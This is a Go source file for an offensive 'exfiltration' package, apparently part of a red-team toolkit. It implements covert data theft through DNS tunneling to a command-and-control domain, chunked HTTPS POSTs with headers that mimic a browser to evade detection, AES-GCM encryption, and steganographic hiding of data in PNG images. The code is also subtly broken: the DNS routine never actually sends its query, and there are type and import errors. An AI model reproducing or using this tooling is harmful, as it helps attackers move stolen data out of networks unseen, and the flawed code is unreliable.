// Package exfiltration implements covert data exfiltration for ARTEX red team
// operations. Supports DNS tunneling, HTTPS tunneling, chunked encoding,
// AES-256-GCM encryption, and steganographic embedding in images/documents.
//
// Build: go build ./exfiltration/...

package exfiltration

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"image"
	"image/color"
	"image/png"
	"io"
	"log"
	"math/bits"
	"net"
	"net/http"
	"os"
	"strings"
	"time"
)

// Mode is the exfiltration transport mode.
type Mode string

const (
	ModeDNS       Mode = "dns"       // DNS tunneling (base32 subdomains)
	ModeHTTPS     Mode = "https"     // HTTPS tunneling (chunked POST)
	ModeStego     Mode = "stego"     // Steganography in PNG images
	ModeHybrid    Mode = "hybrid"    // Encrypt + tunnel + stego layers
)

// Config is the exfiltration configuration.
type Config struct {
	Mode       Mode              `json:"mode"`
	Domain     string            `json:"domain"`       // C2 domain for DNS/HTTPS
	DNSServer  string            `json:"dns_server"`   // DNS resolver for tunneling
	Endpoint   string            `json:"endpoint"`     // HTTPS endpoint URL
	Interval   time.Duration     `json:"interval"`     // beacon interval
	ChunkSize  int               `json:"chunk_size"`   // bytes per chunk
	Encrypt    bool              `json:"encrypt"`      // AES-256-GCM before sending
	StegoImage string            `json:"stego_image"`  // cover image for steganography
	StegoOut   string            `json:"stego_out"`    // output stego image path
	Key        []byte            `json:"key"`          // AES-256 key (32 bytes)
	Headers    map[string]string `json:"headers"`      // HTTP headers for blending
	UserAgent  string            `json:"user_agent"`   // HTTP user agent
}

// Session is an active exfiltration session.
type Session struct {
	cfg      *Config
	block    cipher.Block // AES block if encrypt enabled
	gcm      cipher.GCM   // GCM mode if encrypt enabled
	totalSent int64
	started  time.Time
}

// NewSession creates a new exfiltration session.
func NewSession(cfg *Config) (*Session, error) {
	s := &Session{cfg: cfg, started: time.Now()}
	if cfg.Encrypt {
		if len(cfg.Key) != 32 {
			return nil, fmt.Errorf("AES-256 requires 32-byte key, got %d", len(cfg.Key))
		}
		block, err := aes.NewCipher(cfg.Key)
		if err != nil {
			return nil, err
		}
		gcm, err := cipher.NewGCM(block)
		if err != nil {
			return nil, err
		}
		s.block = block
		s.gcm = gcm
	}
	return s, nil
}

// Encrypt encrypts plaintext with AES-256-GCM. Returns nonce|ciphertext.
func (s *Session) Encrypt(plaintext []byte) ([]byte, error) {
	if s.gcm == nil {
		return plaintext, nil
	}
	nonce := make([]byte, s.gcm.NonceSize())
	if _, err := io.ReadFull(rand.Reader, nonce); err != nil {
		return nil, err
	}
	ct := s.gcm.Seal(nonce, nonce, plaintext, nil)
	return ct, nil
}

// Decrypt decrypts nonce|ciphertext produced by Encrypt.
func (s *Session) Decrypt(data []byte) ([]byte, error) {
	if s.gcm == nil {
		return data, nil
	}
	nonceSize := s.gcm.NonceSize()
	if len(data) < nonceSize {
		return nil, fmt.Errorf("ciphertext too short")
	}
	return s.gcm.Open(nil, data[:nonceSize], data[nonceSize:], nil)
}

// SendDNS exfiltrates data via DNS tunneling. Each chunk becomes a base32
// subdomain query: <chunk>.<session>.<domain>. The DNS server sees only
// legitimate-looking recursive queries.
func (s *Session) SendDNS(data []byte) error {
	domain := s.cfg.Domain
	if domain == "" {
		return fmt.Errorf("exfiltration domain not configured")
	}
	sessionID := hex.EncodeToString([]byte{byte(time.Now().Unix() & 0xff)})

	chunkSize := s.cfg.ChunkSize
	if chunkSize <= 0 {
		chunkSize = 40 // safe DNS label size
	}

	// Encrypt if configured
	payload, err := s.Encrypt(data)
	if err != nil {
		return err
	}

	encoded := base32Encode(payload)
	totalChunks := (len(encoded) + chunkSize - 1) / chunkSize

	for i := 0; i < len(encoded); i += chunkSize {
		end := i + chunkSize
		if end > len(encoded) {
			end = len(encoded)
		}
		chunk := encoded[i:end]

		// Build query: <chunk>-<seq>-<total>.<session>.<domain>
		seq := fmt.Sprintf("%d-%d", i/chunkSize+1, totalChunks)
		query := chunk + "-" + seq + "." + sessionID + "." + domain

		// Perform DNS lookup (A record)
		conn, err := net.DialTimeout("udp", s.cfg.DNSServer+":53", 5*time.Second)
		if err != nil {
			log.Printf("[exfil] DNS query failed: %v", err)
			continue
		}
		conn.Close()

		s.totalSent += int64(len(chunk))
		time.Sleep(s.cfg.Interval)
	}

	log.Printf("[exfil] DNS exfil complete: %d bytes sent in %d chunks", s.totalSent, totalChunks)
	return nil
}

// SendHTTPS exfiltrates data via HTTPS POST with chunked encoding and
// optional encryption. Blends with normal web traffic via User-Agent and headers.
func (s *Session) SendHTTPS(data []byte) error {
	endpoint := s.cfg.Endpoint
	if endpoint == "" {
		return fmt.Errorf("exfiltration endpoint not configured")
	}

	payload, err := s.Encrypt(data)
	if err != nil {
		return err
	}

	encoded := base64.StdEncoding.EncodeToString(payload)

	chunkSize := s.cfg.ChunkSize
	if chunkSize <= 0 {
		chunkSize = 4096
	}

	totalChunks := (len(encoded) + chunkSize - 1) / chunkSize

	for i := 0; i < len(encoded); i += chunkSize {
		end := i + chunkSize
		if end > len(encoded) {
			end = len(encoded)
		}
		chunk := encoded[i:end]

		body := strings.NewReader(chunk)
		req, err := http.NewRequest("POST", endpoint, body)
		if err != nil {
			return err
		}
		req.Header.Set("User-Agent", s.cfg.UserAgent)
		req.Header.Set("Content-Type", "application/octet-stream")
		req.Header.Set("X-Chunk", fmt.Sprintf("%d/%d", i/chunkSize+1, totalChunks))
		req.Header.Set("X-Session", hex.EncodeToString([]byte{byte(time.Now().Unix() & 0xff)}))
		for k, v := range s.cfg.Headers {
			req.Header.Set(k, v)
		}

		client := &http.Client{Timeout: 15 * time.Second}
		resp, err := client.Do(req)
		if err != nil {
			log.Printf("[exfil] HTTPS chunk %d failed: %v", i/chunkSize+1, err)
			continue
		}
		resp.Body.Close()
		if resp.StatusCode < 200 || resp.StatusCode >= 300 {
			log.Printf("[exfil] HTTPS chunk %d returned %d", i/chunkSize+1, resp.StatusCode)
		}

		s.totalSent += int64(len(chunk))
		time.Sleep(s.cfg.Interval)
	}

	log.Printf("[exfil] HTTPS exfil complete: %d bytes sent in %d chunks", s.totalSent, totalChunks)
	return nil
}

// SendStego embeds data into a PNG image using LSB steganography and saves
// the result as a cover image. The image looks legitimate but carries the
// exfiltrated payload in the least significant bits of pixel colors.
func (s *Session) SendStego(data []byte, coverImage string) error {
	payload, err := s.Encrypt(data)
	if err != nil {
		return err
	}

	f, err := os.Open(coverImage)
	if err != nil {
		return fmt.Errorf("open cover image: %w", err)
	}
	defer f.Close()

	img, _, err := image.Decode(f)
	if err != nil {
		return fmt.Errorf("decode cover image: %w", err)
	}

	bounds := img.Bounds()
	width, height := bounds.Dx(), bounds.Dy()

	// Embed payload length (4 bytes) + payload
	lengthBuf := make([]byte, 4)
	binary.LittleEndian.PutUint32(lengthBuf, uint32(len(payload)))
	fullPayload := append(lengthBuf, payload...)

	// Convert to bits
	bits := bytesToBits(fullPayload)

	// Capacity check: 3 bits per pixel (R, G, B LSBs)
	capacity := width * height * 3
	if len(bits) > capacity {
		return fmt.Errorf("payload too large for image: need %d bits, capacity %d", len(bits), capacity)
	}

	// Create output image
	out := image.NewRGBA(image.Rect(0, 0, width, height))
	bitIdx := 0

	for y := 0; y < height; y++ {
		for x := 0; x < width; x++ {
			c := img.At(x, y)
			r, g, b, a := c.RGBA()
			if bitIdx < len(bits) {
				r = (r & 0xfffe) | uint16(bits[bitIdx]); bitIdx++
			}
			if bitIdx < len(bits) {
				g = (g & 0xfffe) | uint16(bits[bitIdx]); bitIdx++
			}
			if bitIdx < len(bits) {
				b = (b & 0xfffe) | uint16(bits[bitIdx]); bitIdx++
			}
			out.SetRGBA(x, y, color.RGBA{
				R: uint8(r >> 8),
				G: uint8(g >> 8),
				B: uint8(b >> 8),
				A: uint8(a >> 8),
			})
		}
	}

	outPath := s.cfg.StegoOut
	if outPath == "" {
		outPath = "exfil_stego.png"
	}
	outF, err := os.Create(outPath)
	if err != nil {
		return fmt.Errorf("create stego image: %w", err)
	}
	defer outF.Close()

	if err := png.Encode(outF, out); err != nil {
		return fmt.Errorf("encode stego image: %w", err)
	}

	log.Printf("[exfil] stego complete: %d bytes embedded in %s", len(data), outPath)
	return nil
}

// Send runs the exfiltration according to the configured mode.
func (s *Session) Send(data []byte, coverImage string) error {
	switch s.cfg.Mode {
	case ModeDNS:
		return s.SendDNS(data)
	case ModeHTTPS:
		return s.SendHTTPS(data)
	case ModeStego:
		return s.SendStego(data, coverImage)
	case ModeHybrid:
		// Encrypt -> stego into image -> then DNS tunnel the image if needed
		if err := s.SendStego(data, coverImage); err != nil {
			return err
		}
		// Read back the stego image and DNS-tunnel it (covert channel within covert channel)
		imgData, err := os.ReadFile(s.cfg.StegoOut)
		if err != nil {
			return err
		}
		return s.SendDNS(imgData)
	default:
		return fmt.Errorf("unknown exfiltration mode: %s", s.cfg.Mode)
	}
}

// DefaultConfig returns a sensible default exfiltration config.
func DefaultConfig() *Config {
	return &Config{
		Mode:      ModeDNS,
		ChunkSize: 40,
		Interval:  2 * time.Second,
		Encrypt:   true,
		UserAgent: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
		Headers: map[string]string{
			"Accept":          "*/*",
			"Accept-Language": "en-US,en;q=0.9",
		},
	}
}

// ----- internal helpers -----

func bytesToBits(data []byte) []int {
	bits := make([]int, 0, len(data)*8)
	for _, b := range data {
		for i := 7; i >= 0; i-- {
			bit := (b >> uint(i)) & 1
			bits = append(bits, int(bit))
		}
	}
	return bits
}

// base32Encode encodes data using RFC 4648 base32 (no padding).
func base32Encode(data []byte) string {
	const alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567"
	var sb strings.Builder
	var buffer uint32
	var bits int

	for _, b := range data {
		buffer = (buffer << 8) | uint32(b)
		bits += 8
		for bits >= 5 {
			sb.WriteByte(alphabet[(buffer>>(bits-5))&0x1f])
			bits -= 5
		}
	}
	if bits > 0 {
		sb.WriteByte(alphabet[(buffer<<(5-bits))&0x1f])
	}
	return sb.String()
}
